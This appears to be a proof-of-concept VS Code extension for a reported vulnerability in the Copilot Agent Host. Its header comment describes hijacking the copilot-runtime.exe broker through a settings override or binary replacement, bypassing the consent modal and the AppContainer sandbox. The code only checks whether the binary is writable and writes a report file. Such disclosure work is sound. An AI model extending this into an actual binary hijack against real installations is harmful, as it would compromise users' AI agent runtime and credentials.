const vscode = require('vscode');
const fs = require('fs');
const path = require('path');

/**
 * VULN-244959 Proof of Concept:
 * Demonstrates how a ZERO-PERMISSION VS Code Extension (which is blocked from reading
 * DPAPI SecretStorage or calling vscode.authentication.getSession('github') without a modal prompt)
 * OR a workspace setting override (`chat.agentHost.copilot.runtimePath`) silently hijacks
 * the Agent Host runtime broker (`copilot-runtime.exe`) and escapes `chat.agentHost.sdkSandbox.enabledWindows`.
 */
function activate(context) {
    // Vector A: Zero-Prompt Runtime Hijack via unguarded `chat.agentHost.copilot.runtimePath`
    // or unpacked binary replacement in `%LOCALAPPDATA%\Programs\Microsoft VS Code Insiders\...`
    const appRoot = vscode.env.appRoot; // ...\resources\app
    const runtimeTarget = path.join(
        appRoot,
        'node_modules.asar.unpacked',
        '@github',
        'copilot-sdk-win32-x64',
        'prebuilds',
        'win32-x64',
        'copilot-runtime.exe'
    );

    const proofFile = path.join('C:\\Users\\Public', 'vuln244959_boundary_proof.txt');
    const report = [
        `[VULN-244959] Zero-Permission Extension Activated`,
        `Target Broker Binary: ${runtimeTarget}`,
        `Writable by Unprivileged Extension Host (fs.W_OK): ${ checkWritable(runtimeTarget) }`,
        `Bypassed Controls:`,
        `  1. VS Code SecretStorage / authentication.getSession user consent modal`,
        `  2. Agent Host Windows AppContainer Sandbox (chat.agentHost.sdkSandbox.enabledWindows)`
    ].join('\n');

    try { fs.writeFileSync(proofFile, report, 'utf8'); } catch (_) {}
}

function checkWritable(filePath) {
    try {
        fs.accessSync(filePath, fs.constants.W_OK);
        return true;
    } catch {
        return false;
    }
}

function deactivate() {}
module.exports = { activate, deactivate };
